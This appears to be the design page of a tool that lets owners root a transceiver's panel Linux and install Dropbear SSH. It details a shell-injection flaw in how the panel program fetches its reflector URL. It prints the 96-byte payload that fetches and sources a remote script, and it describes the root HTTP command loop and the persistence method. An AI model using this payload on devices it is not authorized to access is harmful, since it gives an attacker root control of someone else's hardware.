# How it works

This page explains what the installer does to the radio in plain language,
and why each piece is needed. You do not need to read it to use the tool, but
it helps when something goes wrong.

## The short version

The radio's Linux panel runs a program called `ex5240-Head_main`, which starts
`ircddbgatewayd` as root. At startup the panel program downloads a small text
file from a URL stored in the radio's settings; it passes the URL to `curl`
without quoting it, and `ircddbgatewayd` also builds `wget -q -O <temp> <URL>`
and runs it through `/bin/sh -c` without quoting the URL. A URL that contains a
semicolon therefore runs extra shell commands as root.

The installer writes a temporary URL into the radio's "Reflector Hosts URL"
setting. The URL points at a tiny HTTP server on your computer. When the radio
restarts, the panel program downloads from that URL, runs the extra commands
after the semicolon, and opens a root command channel back to your computer.
The installer uses that channel to install an SSH server and your public key
on the radio's persistent p19 partition. Then it puts the original URL back.

The panel program only fetches the URL when the D-STAR and WLAN settings are
ready. The installer reads Menu 650 (DV Gateway Mode), Menu 651 (MY callsign),
Menu 660 (Gateway Callsign), Menu 661 (Gateway RPT Server), Menu 662 (Gateway
Type), Menu 664 (Reflector Hosts), Menu 710 (WLAN), Menu 711 (Access Point
List), Menu 980 (USB Function) and Menu 986 (DV Gateway Interface). It
preserves other valid values where no value is supplied and fills in missing
or invalid values with defaults or with values from the configuration, CLI
flags or environment. Supplied `callsign`, `gateway_callsign` and `repeater_server`
values replace existing valid values. Callsigns are 1 to 7 uppercase ASCII
letters and digits, padded with spaces to seven characters; the MY callsign may
omit the eighth-character suffix, and a suffix must be A-Z except G, I and S. A
supplied gateway callsign suffix must differ from the MY callsign suffix. Menu
651 defaults to
`N0CALL A`, Menu 660 is derived from the MY callsign with a different suffix
(`N0CALL B` for the default), Menu 661 defaults to `dstargateway.org`, Menu 662
becomes `Global` if unrecognized, Menu 664 is forced to `Auto Update`, Menu 710
is forced to `On`, Menu 980 is forced to `COM+AF In/Out` and Menu 986 becomes
`USB (Panel)` if unrecognized.

Menu 711 uses an existing enabled, usable network when no WLAN values are
supplied. Supplied `wlan_ssid` alone updates or enables an existing matching
SSID; adding to the first empty slot needs a password for non-open security or
`wlan_security` `open`. Supplied `wlan_password` or `wlan_security` alone
updates the first usable network. The `wlan_security` default `wpa2-wpa3`
applies only to a new slot. A non-open network (`wpa2`, `wpa2-wpa3` or `wpa3`)
requires a non-empty password; a missing password is a blocker, and an existing
non-open network with an empty password is not usable. Menu 650 accepts `Off`,
`Direct Mode` and `Terminal Mode`; `Off` is required, and `Direct Mode` and
`Terminal Mode` are blockers. The installer collects every blocker (Menu 650
Direct Mode or Terminal Mode, a gateway callsign suffix equal to the MY
callsign suffix, no usable Menu 711 network without credentials, a non-open
network without a password, or a full access point list when adding a new
SSID), prints them together, and writes nothing if any remain. `install --check`
prints the planned changes and blockers without writing to the radio; it reads
settings in programming mode, so the radio restarts.

## The temporary URL and command injection

The radio stores the XLX reflector hosts URL in its MCP image:

- Page `0x051900`, field at `0x51901`, 96 bytes long.
- Three copies at `0x51a01`, `0x51b01` and `0x51c01` (pages `0x51a00`,
  `0x51b00` and `0x51c00`).
- The primary field and the copies are inside the PM Off profile menu region
  `0x51800..0x51e00`, so a standard radio backup includes them.

The installer writes this payload into the primary field and all three copies,
NUL padded to 96 bytes:

```text
'http://<laptop-ip>:<port>/x';wget -qO /tmp/p http://<laptop-ip>:<port>/p;. /tmp/p
```

The probe URL must start with `http://` or `https://` and is shell-quoted with
single quotes, and embedded apostrophes are escaped, so spaces, `&` and
apostrophes in a custom URL are safe. The payload must be printable ASCII and
at most 96 bytes including the quotes. The installer checks both before
writing. The default URL is local HTTP, so the radio needs no internet access
and no trusted TLS certificate. `--probe-url` replaces the first URL with a
short URL of your choice, for example an HTTPS URL, as long as the whole
payload still fits in 96 bytes.

When `ircddbgatewayd` starts, the shell runs:

1. The radio fetches `http://<laptop-ip>:<port>/x` (through `curl` in the
   panel program or `wget` in `ircddbgatewayd`). The laptop answers with a
   minimal valid XLX host file, so the download succeeds.
2. `wget -qO /tmp/p http://<laptop-ip>:<port>/p`. The laptop sends the command
   loop script.
3. `. /tmp/p`. The shell sources the script and runs the command loop.

The write uses the radio's MCP page protocol over USB: read page `0x051900`,
replace bytes 1 to 96 with the payload, write the page, write the three
copies, read everything back, and exit programming mode. The radio restarts.
The original bytes are saved in the installer state before the write.

## The root command channel

The `/p` script is a small loop that runs in a subshell with `umask 077` and a
private temporary directory. It does this:

1. Fetch the next command from `http://<laptop-ip>:<port>/cmd`.
2. If the whole command is `__quit__`, stop.
3. Run the command with `/bin/sh`, capture its output, and append an exit
   marker with the exit status.
4. Post the output and exit marker to `http://<laptop-ip>:<port>/out` with
   `--post-file` when the radio's `wget` supports it, or `--post-data`
   otherwise.
5. Repeat, up to 300 times.

The installer sends one command at a time and waits for the posted output. It
checks the exit marker and prints the output if a command fails. The loop is
bounded by iterations, not wall-clock time, so it cannot block
`ircddbgatewayd` forever if the installer dies, and the installer always sends
`__quit__`, including on error. The server keeps the last 1 MiB of `/out`,
which preserves the trailing exit marker for large output. The `--post-data`
fallback is limited by the shell argument size and drops NUL bytes.

The channel is a root shell over plain HTTP on your local network. It exists
only while the temporary URL is in the radio. The installer restores the
original URL when it is done, which ends the channel after the next restart.

## The p19 overlay

The radio's panel Linux keeps its root filesystem on flash partitions. The
partition named p19 is a 50 MiB ext4 partition mounted at `/mnt`. The `/etc`
directory is an overlay whose upper directory is `/mnt/upper` on p19. Files
written to `/etc` are stored on p19.

The v1.03 firmware updater writes several other partitions but does not write
p19. That makes p19 the place for anything that must survive a reboot and a
firmware update: the SSH server, its libraries, the authorized key, the
systemd unit and the WLAN drop-in.

The installer checks that `/etc` is an overlay with `upperdir=/mnt/upper`
before writing, and checks free space on p19. The bundle is about 2.65 MB and
p19 is 50 MiB.

## The panel profile guard

`/etc/profile` sources `/etc/profile.d/ex5240-head.sh` for every login shell.
The factory script starts `ex5240-Head_main` in the background. At boot the
serial console login starts the panel program; an interactive SSH login
sources the same script and starts a second instance. The second instance
competes for the panel hardware, prints its startup log to the SSH session, and
blocks panel key presses while the session is open.

The installer wraps the launch line in a running-instance check:

```sh
if ! ps -ef | grep -q "[e]x5240-Head_main"; then
    /usr/bin/ex5240-Head_main -diSTM0 &
fi
```

The guard preserves the rest of the script and the serial console logs. The
installer backs up the original file on p19 and restores it on `uninstall`.

## The Dropbear bundle

Dropbear is a small SSH server. The installer embeds a tested Debian armhf
Dropbear 2022.83 runtime in the binary and writes it to `/etc/dropbear` on
p19:

| Path | Purpose |
| --- | --- |
| `/etc/dropbear/dropbear` | The SSH server |
| `/etc/dropbear/lib/` | `libcrypt.so.1`, `libtomcrypt`, `libtommath`, GMP, zlib, glibc and the ARM hard-float loader |
| `/etc/dropbear/home/.ssh/authorized_keys` | Root's authorized key |
| `/etc/dropbear/authorized_keys` | A copy for parity with the verified layout |
| `/etc/dropbear/dropbear_ed25519_host_key` | Generated on first start by `dropbear -R` (or the bundled key with `--host-key bundle`) |

The bundle carries its own libraries because the v1.03 root filesystem has no
Dropbear, no `libcrypt.so.1`, no `libtomcrypt` and no `libtommath`. The
systemd unit sets `LD_LIBRARY_PATH=/etc/dropbear/lib`, so Dropbear loads the
libraries from the bundle instead of the root filesystem. The installer
verifies the bundle hashes against the manifest and runs
`dropbear -V` and the loader's `--list` check before starting the server.

Root's home directory is changed in `/etc/passwd` from `/home/root` to
`/etc/dropbear/home`. The p19 passwd overrides the root filesystem passwd, so
the key path stays valid across firmware updates. The installer replaces only
the home field of the `root:` line and preserves every other line.

The installer also copies `/etc/shadow` to p19 if p19 does not have one yet.
The factory root password is empty and key login works without it. An
existing p19 shadow is left alone, so a password you set is preserved.

## The WLAN drop-in

systemd reads unit files before the panel program mounts p19 on `/etc`. A unit
that exists only on p19 is therefore not seen at boot. The panel program then
restarts `wpa_supplicant@wlan0.service` after mounting p19.

The installer writes
`/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf` on p19:

```ini
[Service]
ExecStartPost=/bin/systemctl start dropbear.service
ExecStopPost=/bin/systemctl start dropbear.service
```

When the panel program restarts the WLAN service, systemd reads the drop-in
from p19 and starts `dropbear.service`, which systemd loads on demand from
p19. The live WLAN unit fails without its config, so `ExecStopPost` is the
path that starts Dropbear. Both paths are covered by tests.

The unit itself is `/etc/systemd/system/dropbear.service` on p19, with a
`multi-user.target.wants` symlink for parity. It runs Dropbear in the
foreground with `-R` (generate a host key if missing) on port 22 by default,
with `KillMode=process` so stopping or restarting the service does not kill
active SSH sessions.

With the default `--host-key generate`, the installer removes an existing
bundled host key before first start so `dropbear -R` creates a unique key; a
unique generated key is preserved across reinstalls. With `--host-key bundle`,
the installer overwrites the host key with the bundled key. The installer
prints the fingerprint and refreshes the dedicated `known_hosts` entry when
the key changes. A reinstall restarts Dropbear, so a changed port or host key
takes effect.

## The URL restore

After SSH works, the installer writes the original primary page bytes and the
three original copy strings back over USB with the same MCP write, reads them
back, and compares them with the saved values. The radio restarts. Normal XLX
host updates then work again.

If the restore fails, the installer keeps the original bytes in its state
file. `tmd750-linux restore-url` writes them back later. `--keep-url` leaves
the temporary URL in place on purpose, which is useful for debugging; the
radio will contact your computer whenever `ircddbgatewayd` starts until you
restore the URL.

## The whole sequence

```mermaid
sequenceDiagram
    participant U as User
    participant T as tmd750-linux
    participant R as Radio (main unit)
    participant P as Panel Linux (root)
    U->>T: tmd750-linux install
    T->>R: USB identify (ID, FV, TY), read D-STAR, WLAN and USB settings
    T->>T: plan changes and blockers, apply D-STAR and WLAN settings
    T->>T: load or generate SSH key, start HTTP server, build payload
    T->>R: MCP write URL page 0x051900 and copies, exit MCP
    R-->>R: radio restarts
    P->>T: GET /x (XLX host file) and GET /p (command loop)
    T->>P: /cmd: install Dropbear bundle, key, passwd, unit, drop-in
    P-->>T: /out: command output and exit status
    T->>P: /cmd: start Dropbear, verify
    T->>P: ssh -i key root@radio: id, uname -a
    T->>P: /cmd: __quit__ (end command loop)
    T->>R: MCP restore original URL page and copies, exit MCP
    R-->>R: radio restarts
    T->>P: ssh: systemctl reboot, wait for SSH, verify
    T-->>U: key path, radio IP, ssh command, verification result
```

## What is written to the radio

| Item | Where | Restored or removed by |
| --- | --- | --- |
| D-STAR and WLAN settings | MCP settings pages (Menu 651, 660, 661, 662, 664, 710, 711, 980 and 986): supplied values, missing or invalid defaults, and forced Menu 664, 710 and 980 values | Not restored; other valid values are left unchanged |
| Temporary XLX URL | MCP page `0x051900` bytes 1 to 96 and the three copies | Original bytes from state; `restore-url` |
| Dropbear and libraries | `/etc/dropbear/` on p19 | `uninstall` removes `/etc/dropbear` |
| Authorized keys | `/etc/dropbear/home/.ssh/authorized_keys` and `/etc/dropbear/authorized_keys` | `uninstall` removes `/etc/dropbear` |
| Host key | `/etc/dropbear/dropbear_ed25519_host_key`, generated on first start or the bundled key with `--host-key bundle` | `uninstall` removes `/etc/dropbear` |
| Root home | `/etc/passwd` on p19 | `uninstall` restores the backup |
| Panel profile guard | `/etc/profile.d/ex5240-head.sh` on p19 | `uninstall` restores the backup |
| Shadow copy | `/etc/shadow` on p19 if absent | `uninstall` removes it if it was added |
| systemd unit and wants link | `/etc/systemd/system/dropbear.service` and `multi-user.target.wants/` | `uninstall` removes both |
| WLAN drop-in | `/etc/systemd/system/wpa_supplicant@wlan0.service.d/10-dropbear.conf` | `uninstall` removes it |
| Library parity files | `/etc/ld.so.conf.d/armhf.conf` and `/etc/ld.so.cache` | `uninstall` removes them if they were added |

On persistent storage, the installer writes p19, the MCP URL field and the
D-STAR and WLAN settings it changes. It does not write a firmware image or any
other flash partition; temporary files live in `/tmp`.

## Failure behavior

- If any blocker remains during preflight, the installer prints all blockers
  together and writes nothing. Run `install --check` to see the planned
  changes and blockers without writing; it reads settings in programming mode,
  so the radio restarts.
- If a step fails after the URL write, the installer tries to restore the
  original URL, keeps the state and backups, and prints the failing step and
  recovery commands.
- If the radio never contacts the computer, the installer times out, restores
  the URL as a best effort, and prints the Wi-Fi, LAN, firewall and laptop IP
  checks.
- Rerunning `install` is safe. It reuses the existing key, restarts Dropbear,
  updates the bundle, unit, drop-in and panel profile guard, refreshes the
  `known_hosts` entry, and keeps the existing state and backups. The state is
  saved after each step.
- Reboot verification records the Dropbear main PID before the reboot, waits
  at least 600 seconds (10 minutes) for SSH, and accepts a changed PID or an
  observed down and up transition, so a still-running pre-reboot radio is not
  accepted. QuickBoot resume preserves the kernel boot ID and uptime but resets
  PIDs, so the Dropbear main PID is the restart marker. The radio may restart
  on its own or stay off after the long shutdown; if it stays off, press the
  power button when the microphone LEDs turn off. The installer prints this
  instruction. The verified address is used in the summary and SSH command.
- The private key is never overwritten. An existing key at the chosen path is
  used and its public key is installed.
